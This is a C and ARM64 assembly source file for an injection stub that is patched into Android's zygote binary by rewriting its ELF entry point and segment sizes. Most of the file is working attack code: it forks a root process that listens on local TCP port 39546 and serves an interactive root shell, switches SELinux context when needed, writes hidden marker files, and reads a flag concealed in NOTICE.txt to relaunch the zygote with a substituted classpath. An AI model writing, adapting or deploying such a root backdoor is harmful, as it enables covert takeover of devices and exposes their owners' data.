/*
 * zhook.c — injection stub for stock app_process64 (staged as .z1i).
 *
 * The injector:
 *   - links this blob at vaddr 0x3250 (dead VA inside the RX segment),
 *     grows the RX PHDR filesz/memsz 0x1250 -> 0x2000 (ends exactly at
 *     the RW segment, no overlap), and patches e_entry -> 0x3250.
 *   - the file bytes 0x3250..0x4000 were section-free padding.
 *
 * Runtime: kernel -> linker64 (relocates, no RELA entries for this blob:
 * everything is PC-relative) -> jumps to e_entry = zhook_entry with the
 * untouched argc/argv/envp/auxv stack. We fork the root server child,
 * return (AAPCS restores sp), then br back to the original zygote entry
 * (load_base + 0x2000, computed at runtime from `adr` — the blob has no
 * idea where it was loaded). BTI is unenforced (no GNU property note)
 * and the target begins with `bti j` = BR-compatible anyway.
 *
 * Root = TCP 127.0.0.1:39546 -> accept -> dup2 -> /system/bin/sh -i.
 * The child keeps the ZYGOTE domain (no setcon): uid0 + full caps =
 * mounts, dyntransitions to system_server, everything later phases
 * need. This is the only code that must fit the3504-byte gap, so all
 * diagnostics from the loop build are stripped.
 */
typedef unsigned long ul;

static long sc(long n, long a, long b, long c, long d, long e, long f)
{
	register long x8 __asm__("x8") = n;
	register long x0 __asm__("x0") = a;
	register long x1 __asm__("x1") = b;
	register long x2 __asm__("x2") = c;
	register long x3 __asm__("x3") = d;
	register long x4 __asm__("x4") = e;
	register long x5 __asm__("x5") = f;

	__asm__ volatile("svc	0"
			 : "+r"(x0), "+r"(x8)
			 : "r"(x1), "r"(x2), "r"(x3), "r"(x4), "r"(x5)
			 : "memory", "cc");
	return x0;
}

/* dyntransition to shell in the CURRENT (forked) process */
static long setcon_shell(void)
{
	long fd = sc(56, -100, (ul)"/proc/self/attr/current", 1, 0, 0, 0);
	long r;

	if (fd < 0)
		return fd;
	r = sc(64, fd, (ul)"u:r:shell:s0", 12, 0, 0, 0);
	(void)sc(57, fd, 0, 0, 0, 0, 0);
	return r;
}

static void setcomm(const char *s);
static void diecomm(const char *s);

#define SYS_socket 198
#define SYS_bind 200
#define SYS_listen 201
#define SYS_accept 202
#define SYS_dup2 24
#define SYS_close 57
#define SYS_fork 220
#define SYS_execve 221
#define SYS_exit 93
#define SYS_setsid 157

/* root shell over the accepted socket; never returns */
static void serve(long c)
{
	char *sh[3];
	char *envp[3];
	long p;

	p = sc(SYS_fork, 17, 0, 0, 0, 0, 0);
	if (p != 0) {
		(void)sc(SYS_close, c, 0, 0, 0, 0, 0);
		return;
	}
	/* child: interactive root shell, stdio = socket */
	sh[0] = (char *)"/system/bin/sh";
	sh[1] = (char *)"-i";
	sh[2] = 0;
	envp[0] = (char *)"PATH=/product/bin:/system/bin:/system/bin/xbin";
	envp[1] = (char *)"HOME=/data/local/tmp";
	envp[2] = 0;
	(void)sc(SYS_dup2, c, 0, 0, 0, 0, 0);
	(void)sc(SYS_dup2, c, 1, 0, 0, 0, 0);
	(void)sc(SYS_dup2, c, 2, 0, 0, 0, 0);
	if (c > 2)
		(void)sc(SYS_close, c, 0, 0, 0, 0, 0);
	sc(SYS_execve, (ul)"/system/bin/sh", (ul)sh, (ul)envp, 0, 0, 0);
	sc(SYS_exit, 127, 0, 0, 0, 0, 0);
}

/* create+bind+listen 127.0.0.1:39546 in the CURRENT domain.
 * returns the listening fd (>=0) or -errno.
 * NOTE: this blob has NO RW segment (the injector packs everything
 * into the RX gap) — file-scope WRITABLE variables SIGSEGV on store
 * (proved on the host: s_tcp=t faulted at0x3e00). State travels in
 * parameters only. */
static long srv_setup(void)
{
	long t, r, i;
	char b[16];

	t = sc(SYS_socket, 2, 1, 0, 0, 0, 0);	/* AF_INET, SOCK_STREAM */
	if (t < 0)
		return t;
	for (i = 0; i < 16; i++)
		b[i] = 0;
	b[0] = 2;			/* AF_INET */
	b[2] = (char)0x9a;		/* port 39546, network order */
	b[3] = (char)0x7a;
	b[4] = 127;
	b[7] = 1;			/* 127.0.0.1 */
	r = sc(SYS_bind, t, (ul)b, 16, 0, 0, 0);
	if (r != 0) {
		(void)sc(SYS_close, t, 0, 0, 0, 0, 0);
		return r;
	}
	r = sc(SYS_listen, t, 8, 0, 0, 0, 0);
	if (r != 0) {
		(void)sc(SYS_close, t, 0, 0, 0, 0, 0);
		return r;
	}
	return t;		/* success: the listening fd */
}

static void srv_loop(long t)
{
	long c;

	for (;;) {
		c = sc(SYS_accept, t, 0, 0, 0, 0, 0);
		if (c >= 0)
			serve(c);
	}
}

static void setcomm(const char *s)
{
	(void)sc(167, 15, (ul)s, 0, 0, 0, 0);
}

/* write one marker line (works only while still in zygote domain) */
static void mk1(const char *path, const char *s)
{
	long fd = sc(56, -100, (ul)path, 64 | 1 | 512, 0644, 0, 0);

	if (fd >= 0) {
		long n = 0;

		(void)sc(91, fd, 0644, 0, 0, 0, 0);	/* fchmod: zygote
		 * umask 0077 would leave 0600 (shell unreadable) */

		while (s[n])
			n++;
		(void)sc(64, fd, (ul)s, n, 0, 0, 0);
		(void)sc(57, fd, 0, 0, 0, 0, 0);
	}
}

/* server() failure reporting: comm-stage + sleep (a zygote-domain
 * parent reaps our zombie and would erase the comm otherwise) */
static void diecomm(const char *s)
{
	setcomm(s);
	for (;;)
		(void)sc(101, 0, 0, 0, 0, 0, 0);	/* nanosleep(inf) */
}

/* fork the server; parent returns to the asm shim.
 * NOT static: only the inline asm references it, and GCC cannot see
 * through asm (same reason payload.c keeps pw_main global). */
/* entry stack: argc @0, argv @8..., envp after argv's NULL */
static int env_has_guest(unsigned long sp)
{
	long argc = *(long *)sp;
	char **av = (char **)(sp + 8);
	char **ev = av + argc + 1;
	long i, k;

	for (i = 0; ev[i]; i++) {
		const char *e = ev[i];
		const char *m = "ONEOS_GUEST=1";

		for (k = 0; m[k] && e[k] == m[k]; k++)
			;
		if (m[k] == 0)
			return 1;
	}
	return 0;
}

/* read the flag+config prefix from NOTICE.txt (page-cache only: a
 * reboot restores the real file = flag gone = back to stock) */
static long read_flag(char *buf, long cap)
{
	long fd = sc(56, -100, (ul)"/system/etc/NOTICE.txt", 0, 0, 0, 0);
	long n = 0;

	if (fd < 0)
		return fd;
	while (n < cap) {
		long r = sc(63, fd, (ul)(buf + n), cap - n, 0, 0, 0);

		if (r <= 0)
			break;
		n += r;
	}
	(void)sc(57, fd, 0, 0, 0, 0, 0);
	return n;
}

/* parse "GUEST1\nBOOTCLASSPATH=...\nSYSTEMSERVERCLASSPATH=...\n" into
 * an envp (strings NUL-terminated in place), then APPEND the host's
 * original init env (ANDROID_ROOT, ANDROID_DATA, PATH, ... — OneOS's
 * pattern: inherit everything, override the classpath). getenv() returns
 * the FIRST match, so ours must come first. -1 = not our flag. */
static int flag_env(char *buf, long n, char **envp, unsigned long sp)
{
	long i, cnt = 0;
	long argc = *(long *)sp;
	char **av = (char **)(sp + 8);
	char **oenv = av + argc + 1;

	if (n < 6 || buf[0] != 'G' || buf[1] != 'U' || buf[2] != 'E' ||
	    buf[3] != 'S' || buf[4] != 'T' || buf[5] != '1')
		return -1;
	for (i = 0; i < n; i++)
		if (buf[i] == '\n')
			buf[i] = 0;
	for (i = 0; i < n; i++) {
		char *s = buf + i;

		if (s[0] == 'B' && s[1] == 'O' && s[2] == 'O' && s[3] == 'T' &&
		    s[4] == 'C' && s[5] == 'L')
			envp[cnt++] = s;
		else if (s[0] == 'S' && s[1] == 'Y' && s[2] == 'S' &&
			 s[3] == 'T' && s[4] == 'E' && s[5] == 'M' &&
			 s[6] == 'S')
			envp[cnt++] = s;
		while (i < n && buf[i])
			i++;
	}
	if (cnt < 1)
		return -1;
	envp[cnt++] = (char *)"ONEOS_GUEST=1";
	for (i = 0; oenv[i] && cnt < 64; i++) {
		const char *e = oenv[i];
		/* v4.2: skip vars that hijack boot-image path building
		 * (ANDROID_ART_ROOT made ART look for javalib/boot-ext.art
		 * -> imageless -> CheckSystemClass death) and the stock
		 * classpaths we already overrode (ours come first anyway;
		 * dropping them keeps a single clean source of truth). */
		static const char *skip[] = {
			"ANDROID_ART_ROOT=", "BOOTCLASSPATH=",
			"SYSTEMSERVERCLASSPATH=", 0
		};
		int s, hit = 0;

		for (s = 0; skip[s]; s++) {
			const char *p = skip[s];
			int k;

			for (k = 0; p[k] && e[k] == p[k]; k++)
				;
			if (p[k] == 0) {
				hit = 1;
				break;
			}
		}
		if (!hit)
			envp[cnt++] = oenv[i];
	}
	envp[cnt] = 0;
	return 0;
}

/* decimal of v at b (NUL-terminated); returns length */
static int zerr(char *b, long v)
{
	char t[6];
	int k = 0, n = 0;
	unsigned long u;

	if (v < 0) {
		b[n++] = '-';
		u = (unsigned long)(-v);
	} else {
		u = (unsigned long)v;
	}
	if (u == 0)
		t[k++] = '0';
	while (u && k < 5) {
		t[k++] = (char)('0' + (u % 10));
		u /= 10;
	}
	while (k)
		b[n++] = t[--k];
	b[n] = 0;
	return n;
}

void zhook_c(unsigned long sp)
{
	long c;

	/* launched by the takeover: this exec carries ONEOS_GUEST=1 ->
	 * just become the guest zygote (return to the original entry,
	 * app_main reads BOOTCLASSPATH from this very env) */
	if (env_has_guest(sp)) {
		setcomm("zhG");
		return;
	}

	/* takeover armed? NOTICE.txt starts with GUEST1 (flag+config) */
	{
		char fbuf[1536];
		char *envp[70];
		long fn = read_flag(fbuf, sizeof(fbuf));

		if (fn > 0 && flag_env(fbuf, fn, envp, sp) == 0) {
			/* forensics: what env did we actually compose?
			 * (persisted in /data — readable after any reboot) */
			char g[4000];
			int gi = 0;
			long ei;

			g[0] = 'v';
			g[1] = '4';
			g[2] = '1';
			g[gi = 3] = 0;
			for (ei = 0; envp[ei] && gi < 3980; ei++) {
				const char *q = envp[ei];

				g[gi++] = '|';
				while (*q && gi < 3979)
					g[gi++] = *q++;
			}
			g[gi] = 0;
			mk1("/data/dalvik-cache/.genv", g);
			mk1("/data/local/tmp/.genv", g);
			mk1("/data/dalvik-cache/.zh", "v42");
			mk1("/data/local/tmp/.zh", "v42");
			c = sc(SYS_fork, 17, 0, 0, 0, 0, 0);
			if (c == 0) {
				/* launcher: exec the (injected) zygote with
				 * the guest classpath env; original argv
				 * passed through (init's --zygote etc.) */
				char **av = (char **)(sp + 8);

				setcomm("zhL");
				sc(SYS_execve, (ul)"/system/bin/app_process64",
				   (ul)av, (ul)envp, 0, 0, 0);
				diecomm("zhX");	/* exec failed */
			}
			/* parent = init's zygote service placeholder: sleep
			 * forever so init never restarts/re-execs us */
			setcomm("zhP");
			for (;;) {
				long ts[2];

				ts[0] = 1;
				ts[1] = 0;
				(void)sc(101, (ul)ts, 0, 0, 0, 0, 0);
			}
		}
		/* flag malformed: fall through to normal host path */
	}

	/* normal host path: interactive root server (RPC removed — R1
	 * proved zygote cannot read /data/local/tmp, so the file poller
	 * never fired) */
	mk1("/data/dalvik-cache/.zh", "1");
	c = sc(SYS_fork, 17, 0, 0, 0, 0, 0);
	if (c == 0) {
		char e[10];
		long t;

		(void)sc(SYS_setsid, 0, 0, 0, 0, 0, 0);
		setcomm("zh0");
		t = srv_setup();
		if (t >= 0) {
			mk1("/data/dalvik-cache/.ze", "zOK");
			setcomm("zhZ");	/* ZYGOTE-domain root shell */
			srv_loop(t);
		}
		e[0] = 'z';
		zerr(e + 1, t);
		mk1("/data/dalvik-cache/.ze", e);
		if (setcon_shell() < 0)
			diecomm("zhD1");
		t = srv_setup();
		if (t >= 0) {
			setcomm("zhOK");
			srv_loop(t);
		}
		{
			char b[10];

			b[0] = 'z';
			b[1] = 'h';
			b[2] = 'B';
			zerr(b + 3, t);
			diecomm(b);
		}
	}
	/* parent: return -> original entry (host zygote) */
}

__asm__(
	".text\n"
	".global zhook_entry\n"
	".type zhook_entry, %function\n"
	"zhook_entry:\n"
	"	mov	x0, sp\n"
	"	bl	zhook_c\n"	/* x0 = entry stack; sp untouched */
	"	adr	x9, zhook_entry\n"	/* runtime addr = base+0x3250 */
	"	ldr	x10, .Ldelta\n"	/*0x2000 - 0x3250 = -0x1250 */
	"	add	x10, x9, x10\n"	/* base+0x2000 = original entry */
	"	br	x10\n"
	".Ldelta:\n"
	"	.quad	0x2000 - 0x3250\n"	/* original entry - our vaddr */
	".size zhook_entry, .-zhook_entry\n"
);
